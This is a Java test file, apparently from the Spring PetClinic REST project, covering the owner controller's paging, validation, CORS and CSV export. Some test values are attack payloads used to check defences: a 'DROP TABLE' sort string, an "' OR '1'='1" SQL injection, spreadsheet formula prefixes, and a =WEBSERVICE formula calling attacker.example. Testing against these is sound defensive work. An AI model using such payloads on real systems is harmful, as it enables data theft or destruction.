/*
 * Copyright 2016-2017 the original author or authors.
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package org.springframework.samples.petclinic.rest.controller;

import org.springframework.dao.DataIntegrityViolationException;
import org.springframework.data.domain.PageImpl;
import org.springframework.data.domain.PageRequest;
import org.springframework.data.domain.Sort;
import org.springframework.samples.petclinic.rest.controller.v1.OwnerRestControllerV1;
import tools.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.junit.jupiter.params.provider.ValueSource;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.samples.petclinic.mapper.OwnerMapper;
import org.springframework.samples.petclinic.mapper.PetMapper;
import org.springframework.samples.petclinic.mapper.VisitMapper;
import org.springframework.samples.petclinic.model.Owner;
import org.springframework.samples.petclinic.rest.advice.ExceptionControllerAdvice;
import org.springframework.samples.petclinic.rest.dto.OwnerDto;
import org.springframework.samples.petclinic.rest.dto.PetDto;
import org.springframework.samples.petclinic.rest.dto.PetTypeDto;
import org.springframework.samples.petclinic.rest.dto.VisitDto;
import org.springframework.samples.petclinic.service.ClinicService;
import org.springframework.samples.petclinic.service.clinicService.ApplicationTestConfig;
import org.springframework.security.test.context.support.WithMockUser;
import org.springframework.test.context.ContextConfiguration;
import org.springframework.test.context.bean.override.mockito.MockitoBean;
import org.springframework.test.context.web.WebAppConfiguration;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.result.MockMvcResultHandlers;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;

import java.time.LocalDate;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;

import static org.mockito.ArgumentMatchers.any;
import static org.hamcrest.Matchers.containsString;
import static org.mockito.BDDMockito.given;
import static org.mockito.Mockito.doThrow;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.verifyNoInteractions;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.*;


/**
 * Test class for {@link OwnerRestControllerV1}
 *
 * @author Vitaliy Fedoriv
 */
@SpringBootTest
@ContextConfiguration(classes = ApplicationTestConfig.class)
@WebAppConfiguration
class OwnerRestControllerV1Tests {

    @Autowired
    private OwnerRestControllerV1 ownerRestControllerV1;

    @Autowired
    private OwnerMapper ownerMapper;

    @Autowired
    private PetMapper petMapper;

    @Autowired
    private VisitMapper visitMapper;

    @MockitoBean
    private ClinicService clinicService;

    private MockMvc mockMvc;

    private List<OwnerDto> owners;

    private List<PetDto> pets;

    private List<VisitDto> visits;

    @BeforeEach
    void initOwners() {
        this.mockMvc = MockMvcBuilders.standaloneSetup(ownerRestControllerV1)
            .setControllerAdvice(new ExceptionControllerAdvice())
            .build();
        owners = new ArrayList<>();

        OwnerDto ownerWithPet = new OwnerDto();
        owners.add(ownerWithPet.id(1).firstName("George").lastName("Franklin").address("110 W. Liberty St.").city("Madison").telephone("6085551023").addPetsItem(getTestPetWithIdAndName(1, "Rosy")));
        OwnerDto owner = new OwnerDto();
        owners.add(owner.id(2).firstName("Betty").lastName("Davis").address("638 Cardinal Ave.").city("Sun Prairie").telephone("6085551749"));
        owner = new OwnerDto();
        owners.add(owner.id(3).firstName("Eduardo").lastName("Rodriquez").address("2693 Commerce St.").city("McFarland").telephone("6085558763"));
        owner = new OwnerDto();
        owners.add(owner.id(4).firstName("Harold").lastName("Davis").address("563 Friendly St.").city("Windsor").telephone("6085553198"));

        PetTypeDto petType = new PetTypeDto();
        petType.id(2)
            .name("dog");

        pets = new ArrayList<>();
        PetDto pet = new PetDto();
        pets.add(pet.id(3)
            .name("Rosy")
            .birthDate(LocalDate.now())
            .type(petType));

        pet = new PetDto();
        pets.add(pet.id(4)
            .name("Jewel")
            .birthDate(LocalDate.now())
            .type(petType));

        visits = new ArrayList<>();
        VisitDto visit = new VisitDto();
        visit.setId(2);
        visit.setPetId(pet.getId());
        visit.setDate(LocalDate.now());
        visit.setDescription("rabies shot");
        visits.add(visit);

        visit = new VisitDto();
        visit.setId(3);
        visit.setPetId(pet.getId());
        visit.setDate(LocalDate.now());
        visit.setDescription("neutered");
        visits.add(visit);
    }

    private PetDto getTestPetWithIdAndName(final int id, final String name) {
        PetTypeDto petType = new PetTypeDto();
        PetDto pet = new PetDto();
        pet.id(id).name(name).birthDate(LocalDate.now()).type(petType.id(2).name("dog")).addVisitsItem(getTestVisitForPet(1));
        return pet;
    }

    private VisitDto getTestVisitForPet(final int id) {
        VisitDto visit = new VisitDto();
        return visit.id(id).date(LocalDate.now()).description("test" + id);
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnerSuccess() throws Exception {
        given(this.clinicService.findOwnerById(1)).willReturn(ownerMapper.toOwner(owners.get(0)));
        this.mockMvc.perform(get("/api/owners/1")
                .accept(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isOk())
            .andExpect(content().contentType("application/json"))
            .andExpect(jsonPath("$.id").value(1))
            .andExpect(jsonPath("$.firstName").value("George"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnerNotFound() throws Exception {
        given(this.clinicService.findOwnerById(2)).willReturn(null);
        this.mockMvc.perform(get("/api/owners/2")
                .accept(MediaType.APPLICATION_JSON))
            .andExpect(status().isNotFound());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersListSuccess() throws Exception {
        owners.remove(0);
        owners.remove(1);
        given(this.clinicService.findOwnerByLastName("Davis")).willReturn(ownerMapper.toOwners(owners));
        this.mockMvc.perform(get("/api/owners?lastName=Davis")
                .accept(MediaType.APPLICATION_JSON))
            .andExpect(status().isOk())
            .andExpect(content().contentType("application/json"))
            .andExpect(jsonPath("$.[0].id").value(2))
            .andExpect(jsonPath("$.[0].firstName").value("Betty"))
            .andExpect(jsonPath("$.[1].id").value(4))
            .andExpect(jsonPath("$.[1].firstName").value("Harold"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersListNotFound() throws Exception {
        owners.clear();
        given(this.clinicService.findOwnerByLastName("0")).willReturn(ownerMapper.toOwners(owners));
        this.mockMvc.perform(get("/api/owners?lastName=0")
                .accept(MediaType.APPLICATION_JSON))
            .andExpect(status().isNotFound());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetAllOwnersSuccess() throws Exception {
        owners.remove(0);
        owners.remove(1);
        given(this.clinicService.findAllOwners()).willReturn(ownerMapper.toOwners(owners));
        this.mockMvc.perform(get("/api/owners")
                .accept(MediaType.APPLICATION_JSON))
            .andExpect(status().isOk())
            .andExpect(header().string("X-Total-Count", "2"))
            .andExpect(content().contentType("application/json"))
            .andExpect(jsonPath("$.[0].id").value(2))
            .andExpect(jsonPath("$.[0].firstName").value("Betty"))
            .andExpect(jsonPath("$.[1].id").value(4))
            .andExpect(jsonPath("$.[1].firstName").value("Harold"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetAllOwnersNotFound() throws Exception {
        owners.clear();
        given(this.clinicService.findAllOwners()).willReturn(ownerMapper.toOwners(owners));
        this.mockMvc.perform(get("/api/owners")
                .accept(MediaType.APPLICATION_JSON))
            .andExpect(status().isNotFound())
            .andExpect(header().string("X-Total-Count", "0"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersPageWithSorting() throws Exception {
        owners.add(new OwnerDto().id(5).firstName("Peter").lastName("McTavish")
            .address("123 Main St.").city("Madison").telephone("6085555555"));
        PageRequest request = PageRequest.of(1, 5, Sort.by(Sort.Direction.DESC, "lastName"));
        given(this.clinicService.findOwners(null, request))
            .willReturn(new PageImpl<>(new ArrayList<>(ownerMapper.toOwners(owners)), request, 10));
        this.mockMvc.perform(get("/api/owners").param("page", "1").param("size", "5").param("sort", "lastName,desc"))
            .andExpect(status().isOk())
            .andExpect(header().string("X-Total-Count", "10"))
            .andExpect(jsonPath("$.length()").value(5))
            .andExpect(jsonPath("$[0].id").value(1))
            .andExpect(jsonPath("$[4].id").value(5));
        verify(this.clinicService).findOwners(null, request);
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersPageExposesTotalCountToCrossOriginClients() throws Exception {
        PageRequest request = PageRequest.of(0, 20, Sort.by("id"));
        given(this.clinicService.findOwners(null, request))
            .willReturn(new PageImpl<>(new ArrayList<>(ownerMapper.toOwners(owners)), request, 4));
        this.mockMvc.perform(get("/api/owners").param("page", "0")
                .header("Origin", "http://localhost:4200"))
            .andExpect(status().isOk())
            .andExpect(header().string("X-Total-Count", "4"))
            .andExpect(header().string("Access-Control-Allow-Origin", "http://localhost:4200"))
            .andExpect(header().string("Access-Control-Expose-Headers", containsString("X-Total-Count")))
            .andExpect(header().string("Access-Control-Expose-Headers", containsString("errors")))
            .andExpect(header().string("Access-Control-Expose-Headers", containsString("content-type")));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersPageRejectsUntrustedOrigin() throws Exception {
        this.mockMvc.perform(get("/api/owners").param("page", "0")
                .header("Origin", "https://untrusted.example"))
            .andExpect(status().isForbidden())
            .andExpect(header().doesNotExist("Access-Control-Allow-Origin"));
        verifyNoInteractions(this.clinicService);
    }

    @ParameterizedTest
    @ValueSource(strings = {"page", "size", "sort"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersPageDefaults(String parameter) throws Exception {
        String value = switch (parameter) {
            case "page" -> "0";
            case "size" -> "20";
            default -> "city,asc";
        };
        Sort ordering = Sort.by("sort".equals(parameter) ? "city" : "id");
        PageRequest request = PageRequest.of(0, 20, ordering);
        given(this.clinicService.findOwners(null, request))
            .willReturn(new PageImpl<>(new ArrayList<>(ownerMapper.toOwners(owners)), request, 4));
        this.mockMvc.perform(get("/api/owners").param(parameter, value))
            .andExpect(status().isOk())
            .andExpect(header().string("X-Total-Count", "4"))
            .andExpect(jsonPath("$.length()").value(4));
        verify(this.clinicService).findOwners(null, request);
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetFilteredOwnersEmptyPage() throws Exception {
        PageRequest request = PageRequest.of(2, 5, Sort.by("id"));
        given(this.clinicService.findOwners("Davis", request))
            .willReturn(new PageImpl<>(List.of(), request, 2));
        this.mockMvc.perform(get("/api/owners").param("lastName", "Davis").param("page", "2").param("size", "5"))
            .andExpect(status().isOk())
            .andExpect(header().string("X-Total-Count", "2"))
            .andExpect(content().json("[]"));
    }

    @ParameterizedTest
    @ValueSource(strings = {"0", "101", "-1"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersInvalidSize(String size) throws Exception {
        assertInvalidOwnerParameter("size", size);
        verifyNoInteractions(this.clinicService);
    }

    @ParameterizedTest
    @ValueSource(strings = {"-1", "2147483647"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersInvalidPage(String page) throws Exception {
        assertInvalidOwnerParameter("page", page);
        verifyNoInteractions(this.clinicService);
    }

    @ParameterizedTest
    @CsvSource({"page,abc", "size,abc", "page,2147483648", "size,2147483648",
        "page,-2147483649", "size,-2147483649"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersPaginationTypeMismatch(String parameter, String value) throws Exception {
        this.mockMvc.perform(get("/api/owners").param(parameter, value))
            .andExpect(status().isBadRequest())
            .andExpect(content().contentType(MediaType.APPLICATION_PROBLEM_JSON))
            .andExpect(jsonPath("$.status").value(400))
            .andExpect(jsonPath("$.title").value("MethodArgumentTypeMismatchException"))
            .andExpect(jsonPath("$.detail").value("The request contains invalid or missing parameters"))
            .andExpect(jsonPath("$.timestamp").exists())
            .andExpect(jsonPath("$.schemaValidationErrors").isEmpty());
        verifyNoInteractions(this.clinicService);
    }

    @ParameterizedTest
    @ValueSource(strings = {"id,asc", "lastName", "city,invalid", "city,asc;DROP TABLE owners", ""})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testGetOwnersInvalidSort(String sort) throws Exception {
        assertInvalidOwnerParameter("sort", sort);
        verifyNoInteractions(this.clinicService);
    }

    private void assertInvalidOwnerParameter(String parameter, String value) throws Exception {
        this.mockMvc.perform(get("/api/owners").param(parameter, value))
            .andExpect(status().isBadRequest())
            .andExpect(content().contentType(MediaType.APPLICATION_PROBLEM_JSON))
            .andExpect(jsonPath("$.status").value(400))
            .andExpect(jsonPath("$.title").value("ConstraintViolationException"))
            .andExpect(jsonPath("$.type").value("http://localhost/api/owners"))
            .andExpect(jsonPath("$.detail").value("The request contains invalid or missing parameters"))
            .andExpect(jsonPath("$.timestamp").exists())
            .andExpect(jsonPath("$.schemaValidationErrors").isEmpty());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersSortedWithDownloadHeaders() throws Exception {
        given(this.clinicService.findAllOwners())
            .willReturn(ownerMapper.toOwners(List.of(owners.get(1), owners.get(0))));
        this.mockMvc.perform(get("/api/owners/export").accept("text/csv"))
            .andExpect(status().isOk())
            .andExpect(content().contentType("text/csv; charset=UTF-8"))
            .andExpect(header().string("Content-Disposition", "attachment; filename=\"owners.csv\""))
            .andExpect(content().string("""
                id,firstName,lastName,address,city,telephone
                1,George,Franklin,110 W. Liberty St.,Madison,6085551023
                2,Betty,Davis,638 Cardinal Ave.,Sun Prairie,6085551749
                """.replace("\n", "\r\n")));
    }

    @ParameterizedTest
    @CsvSource(value = {
        "dAv,NULL,2;4",
        "NULL,sUn PrAiRiE,2",
        "Da,sUN pRAIRIE,2",
        "Da,Madison,NULL",
        "avis,NULL,NULL",
        "NULL,Sun,NULL",
        "%,NULL,NULL",
        "NULL,Sun Prairie' OR '1'='1,NULL",
        "'',NULL,1;2;3;4",
        "NULL,'',NULL"
    }, nullValues = "NULL")
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersFilters(String lastName, String city, String expectedIds) throws Exception {
        given(this.clinicService.findAllOwners()).willReturn(ownerMapper.toOwners(owners));
        var request = get("/api/owners/export").accept("text/csv");
        if (lastName != null) {
            request.param("lastName", lastName);
        }
        if (city != null) {
            request.param("city", city);
        }
        StringBuilder expected = new StringBuilder("id,firstName,lastName,address,city,telephone\r\n");
        if (expectedIds != null) {
            for (String id : expectedIds.split(";")) {
                OwnerDto owner = owners.get(Integer.parseInt(id) - 1);
                expected.append(String.join(",", id, owner.getFirstName(), owner.getLastName(),
                    owner.getAddress(), owner.getCity(), owner.getTelephone())).append("\r\n");
            }
        }
        this.mockMvc.perform(request)
            .andExpect(status().isOk())
            .andExpect(content().string(expected.toString()));
        verify(this.clinicService).findAllOwners();
    }

    @ParameterizedTest
    @ValueSource(strings = {"lastName", "city"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersRejectsOversizedFilters(String parameter) throws Exception {
        this.mockMvc.perform(get("/api/owners/export").param(parameter, "x".repeat(81)))
            .andExpect(status().isBadRequest())
            .andExpect(content().contentType(MediaType.APPLICATION_PROBLEM_JSON))
            .andExpect(jsonPath("$.status").value(400));
        verifyNoInteractions(this.clinicService);
    }

    @ParameterizedTest
    @ValueSource(strings = {"lastName", "city"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersAcceptsMaximumLengthFilters(String parameter) throws Exception {
        OwnerDto owner = owners.get(0);
        if ("lastName".equals(parameter)) {
            owner.setLastName("x".repeat(80));
        } else {
            owner.setCity("x".repeat(80));
        }
        given(this.clinicService.findAllOwners()).willReturn(ownerMapper.toOwners(List.of(owner)));
        this.mockMvc.perform(get("/api/owners/export").param(parameter, "X".repeat(80)))
            .andExpect(status().isOk())
            .andExpect(content().string("id,firstName,lastName,address,city,telephone\r\n"
                + String.join(",", "1", owner.getFirstName(), owner.getLastName(), owner.getAddress(),
                    owner.getCity(), owner.getTelephone()) + "\r\n"));
    }

    @ParameterizedTest
    @ValueSource(strings = {"=", "+", "-", "@"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersQuotesAndProtectsFormulas(String prefix) throws Exception {
        OwnerDto owner = owners.get(0);
        owner.setFirstName(prefix + "SUM(1,2)");
        owner.setLastName("O\"Brien");
        owner.setAddress("123, Main Street");
        owner.setCity("Line\rBreak\nCity");
        owner.setTelephone(prefix + "123456789");
        given(this.clinicService.findAllOwners()).willReturn(ownerMapper.toOwners(List.of(owner)));
        this.mockMvc.perform(get("/api/owners/export").accept("text/csv"))
            .andExpect(status().isOk())
            .andExpect(content().string("id,firstName,lastName,address,city,telephone\r\n"
                + "1,\"'" + prefix + "SUM(1,2)\",\"O\"\"Brien\",\"123, Main Street\","
                + "\"Line\rBreak\nCity\",'" + prefix + "123456789\r\n"));
    }

    @ParameterizedTest
    @ValueSource(strings = {"\t", "\r", "\n", " ", " \t\r\n", "\f", "\u0000", "\u00a0", "\u2003"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersProtectsFormulasAfterWhitespaceInOwnerUpdate(String prefix) throws Exception {
        OwnerDto owner = owners.get(0);
        Owner storedOwner = ownerMapper.toOwner(owner);
        owner.setAddress(prefix + "=WEBSERVICE(\"https://attacker.example/\")");
        owner.setCity(prefix + "+SUM(1,2)");
        given(this.clinicService.findOwnerById(1)).willReturn(storedOwner);
        given(this.clinicService.findAllOwners()).willReturn(List.of(storedOwner));

        this.mockMvc.perform(put("/api/owners/1")
                .content(new ObjectMapper().writeValueAsString(owner))
                .contentType(MediaType.APPLICATION_JSON))
            .andExpect(status().isNoContent());
        verify(this.clinicService).saveOwner(storedOwner);

        this.mockMvc.perform(get("/api/owners/export").accept("text/csv"))
            .andExpect(status().isOk())
            .andExpect(content().string("id,firstName,lastName,address,city,telephone\r\n"
                + "1,George,Franklin,\"'" + prefix + "=WEBSERVICE(\"\"https://attacker.example/\"\")\","
                + "\"'" + prefix + "+SUM(1,2)\",6085551023\r\n"));
    }

    @ParameterizedTest
    @ValueSource(strings = {"\t", "\r", "\n"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersProtectsLeadingControls(String prefix) throws Exception {
        OwnerDto owner = owners.get(0);
        owner.setAddress(prefix + "Main, Street");
        given(this.clinicService.findAllOwners()).willReturn(ownerMapper.toOwners(List.of(owner)));
        this.mockMvc.perform(get("/api/owners/export").accept("text/csv"))
            .andExpect(status().isOk())
            .andExpect(content().string("id,firstName,lastName,address,city,telephone\r\n"
                + "1,George,Franklin,\"'" + prefix + "Main, Street\",Madison,6085551023\r\n"));
    }

    @ParameterizedTest
    @ValueSource(strings = {" Main Street", " ", "\u00a0Main Street"})
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersPreservesNonFormulaWhitespace(String address) throws Exception {
        OwnerDto owner = owners.get(0);
        owner.setAddress(address);
        given(this.clinicService.findAllOwners()).willReturn(ownerMapper.toOwners(List.of(owner)));
        this.mockMvc.perform(get("/api/owners/export").accept("text/csv"))
            .andExpect(status().isOk())
            .andExpect(content().string("id,firstName,lastName,address,city,telephone\r\n"
                + "1,George,Franklin," + address + ",Madison,6085551023\r\n"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersEmptyList() throws Exception {
        given(this.clinicService.findAllOwners()).willReturn(List.of());
        this.mockMvc.perform(get("/api/owners/export").accept("text/csv"))
            .andExpect(status().isOk())
            .andExpect(content().string("id,firstName,lastName,address,city,telephone\r\n"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testExportOwnersEmptyCellsAndUtf8() throws Exception {
        OwnerDto owner = owners.get(0);
        owner.setFirstName("Ren\u00e9");
        owner.setLastName("");
        owner.setAddress(null);
        given(this.clinicService.findAllOwners()).willReturn(ownerMapper.toOwners(List.of(owner)));
        this.mockMvc.perform(get("/api/owners/export").accept("text/csv"))
            .andExpect(status().isOk())
            .andExpect(content().bytes("""
                id,firstName,lastName,address,city,telephone
                1,Ren\u00e9,,,Madison,6085551023
                """.replace("\n", "\r\n").getBytes(StandardCharsets.UTF_8)));
    }

    @ParameterizedTest
    @ValueSource(strings = {"/api/owners/export", "/api/owners"})
    @WithMockUser(roles = "VET_ADMIN")
    void testOwnersReadWithoutOwnerAdminIsForbidden(String path) throws Exception {
        this.mockMvc.perform(get(path))
            .andExpect(status().isForbidden());
        verifyNoInteractions(this.clinicService);
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testCreateOwnerSuccess() throws Exception {
        OwnerDto newOwnerDto = owners.get(0);
        newOwnerDto.setId(null);
        ObjectMapper mapper = new ObjectMapper();
        String newOwnerAsJSON = mapper.writeValueAsString(newOwnerDto);
        this.mockMvc.perform(post("/api/owners")
                .content(newOwnerAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isCreated());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testCreateOwnerError() throws Exception {
        OwnerDto newOwnerDto = owners.get(0);
        newOwnerDto.setId(null);
        newOwnerDto.setFirstName(null);
        ObjectMapper mapper = new ObjectMapper();
        String newOwnerAsJSON = mapper.writeValueAsString(newOwnerDto);
        this.mockMvc.perform(post("/api/owners")
                .content(newOwnerAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isBadRequest());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testUpdateOwnerSuccess() throws Exception {
        given(this.clinicService.findOwnerById(1)).willReturn(ownerMapper.toOwner(owners.get(0)));
        int ownerId = owners.get(0).getId();
        OwnerDto updatedOwnerDto = new OwnerDto();
        // body.id = ownerId which is used in url path
        updatedOwnerDto.setId(ownerId);
        updatedOwnerDto.setFirstName("GeorgeI");
        updatedOwnerDto.setLastName("Franklin");
        updatedOwnerDto.setAddress("110 W. Liberty St.");
        updatedOwnerDto.setCity("Madison");
        updatedOwnerDto.setTelephone("6085551023");
        ObjectMapper mapper = new ObjectMapper();
        String newOwnerAsJSON = mapper.writeValueAsString(updatedOwnerDto);
        this.mockMvc.perform(put("/api/owners/" + ownerId)
                .content(newOwnerAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(content().contentType("application/json"))
            .andExpect(status().isNoContent());

        this.mockMvc.perform(get("/api/owners/" + ownerId)
                .accept(MediaType.APPLICATION_JSON).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isOk())
            .andExpect(content().contentType("application/json"))
            .andExpect(jsonPath("$.id").value(ownerId))
            .andExpect(jsonPath("$.firstName").value("GeorgeI"));

    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testUpdateOwnerSuccessNoBodyId() throws Exception {
        given(this.clinicService.findOwnerById(1)).willReturn(ownerMapper.toOwner(owners.get(0)));
        int ownerId = owners.get(0).getId();
        OwnerDto updatedOwnerDto = new OwnerDto();
        updatedOwnerDto.setFirstName("GeorgeI");
        updatedOwnerDto.setLastName("Franklin");
        updatedOwnerDto.setAddress("110 W. Liberty St.");
        updatedOwnerDto.setCity("Madison");

        updatedOwnerDto.setTelephone("6085551023");
        ObjectMapper mapper = new ObjectMapper();
        String newOwnerAsJSON = mapper.writeValueAsString(updatedOwnerDto);
        this.mockMvc.perform(put("/api/owners/" + ownerId)
                .content(newOwnerAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(content().contentType("application/json"))
            .andExpect(status().isNoContent());

        this.mockMvc.perform(get("/api/owners/" + ownerId)
                .accept(MediaType.APPLICATION_JSON).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isOk())
            .andExpect(content().contentType("application/json"))
            .andExpect(jsonPath("$.id").value(ownerId))
            .andExpect(jsonPath("$.firstName").value("GeorgeI"));

    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testUpdateOwnerError() throws Exception {
        OwnerDto newOwnerDto = owners.get(0);
        newOwnerDto.setFirstName("");
        ObjectMapper mapper = new ObjectMapper();
        String newOwnerAsJSON = mapper.writeValueAsString(newOwnerDto);
        this.mockMvc.perform(put("/api/owners/1")
                .content(newOwnerAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isBadRequest());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testDeleteOwnerSuccess() throws Exception {
        OwnerDto newOwnerDto = owners.get(0);
        ObjectMapper mapper = new ObjectMapper();
        String newOwnerAsJSON = mapper.writeValueAsString(newOwnerDto);
        final Owner owner = ownerMapper.toOwner(owners.get(0));
        given(this.clinicService.findOwnerById(1)).willReturn(owner);
        this.mockMvc.perform(delete("/api/owners/1")
                .content(newOwnerAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isNoContent());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testDeleteOwnerError() throws Exception {
        OwnerDto newOwnerDto = owners.get(0);
        ObjectMapper mapper = new ObjectMapper();
        String newOwnerAsJSON = mapper.writeValueAsString(newOwnerDto);
        given(this.clinicService.findOwnerById(999)).willReturn(null);
        this.mockMvc.perform(delete("/api/owners/999")
                .content(newOwnerAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isNotFound());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testCreatePetSuccess() throws Exception {
        final Owner owner = ownerMapper.toOwner(owners.get(0));
        given(this.clinicService.findOwnerById(1)).willReturn(owner);
        PetDto newPet = pets.get(0);
        newPet.setId(999);
        ObjectMapper mapper = new ObjectMapper();
        String newPetAsJSON = mapper.writeValueAsString(newPet);
        System.err.println("--> newPetAsJSON=" + newPetAsJSON);
        this.mockMvc.perform(post("/api/owners/1/pets")
                .content(newPetAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isCreated());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testCreatePetError() throws Exception {
        PetDto newPet = pets.get(0);
        newPet.setId(null);
        newPet.setName(null);
        ObjectMapper mapper = new ObjectMapper();
        String newPetAsJSON = mapper.writeValueAsString(newPet);
        this.mockMvc.perform(post("/api/owners/1/pets")
                .content(newPetAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isBadRequest()).andDo(MockMvcResultHandlers.print());
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testCreatePetWithEmptyNameShouldReturnBadRequest() throws Exception {
        PetDto newPet = pets.get(0);
        newPet.setId(null);
        newPet.setName("");
        ObjectMapper mapper = new ObjectMapper();
        String newPetAsJSON = mapper.writeValueAsString(newPet);
        this.mockMvc.perform(post("/api/owners/1/pets")
                .content(newPetAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isBadRequest())
            .andExpect(jsonPath("$.title").value("MethodArgumentNotValidException"))
            .andExpect(jsonPath("$.schemaValidationErrors[0].field").value("name"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testCreatePetWithoutBirthDateShouldReturnBadRequest() throws Exception {
        PetDto newPet = pets.get(0);
        newPet.setId(null);
        newPet.setBirthDate(null);
        ObjectMapper mapper = new ObjectMapper();
        String newPetAsJSON = mapper.writeValueAsString(newPet);
        this.mockMvc.perform(post("/api/owners/1/pets")
                .content(newPetAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andExpect(status().isBadRequest())
            .andExpect(jsonPath("$.title").value("MethodArgumentNotValidException"))
            .andExpect(jsonPath("$.schemaValidationErrors[0].field").value("birthDate"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testCreatePetShouldNotExposeTechnicalDetails() throws Exception {
        PetDto newPet = pets.get(0);
        newPet.setId(null);
        ObjectMapper mapper = new ObjectMapper();
        String newPetAsJSON = mapper.writeValueAsString(newPet);
        String technicalMessage = "could not execute statement; SQL [insert into pets ...]; constraint [fk_pet_owner]";
        given(this.clinicService.findOwnerById(1)).willReturn(ownerMapper.toOwner(owners.get(0)));
        doThrow(new DataIntegrityViolationException(technicalMessage)).when(this.clinicService).savePet(any());
        this.mockMvc.perform(post("/api/owners/1/pets")
                .content(newPetAsJSON).accept(MediaType.APPLICATION_JSON_VALUE).contentType(MediaType.APPLICATION_JSON_VALUE))
            .andDo(MockMvcResultHandlers.print())
            .andExpect(status().isNotFound())
            .andExpect(jsonPath("$.detail").value("The requested resource could not be processed due to a data constraint violation"));
    }

    @Test
    @WithMockUser(roles = "OWNER_ADMIN")
    void testCreatePetWithUnknownOwnerShouldReturnNotFound() throws Exception {
        PetDto newPet = pets.get(0);
        newPet.setId(null);
        ObjectMapper mapper = new ObjectMapper();
        String newPetAsJSON = mapper.writeValueAsString(newPet);
        given(this.clinicService.findOwnerById(1000000)).willReturn(null);
        this.mockMvc.perform(post("/api/owners/1000000/pets")
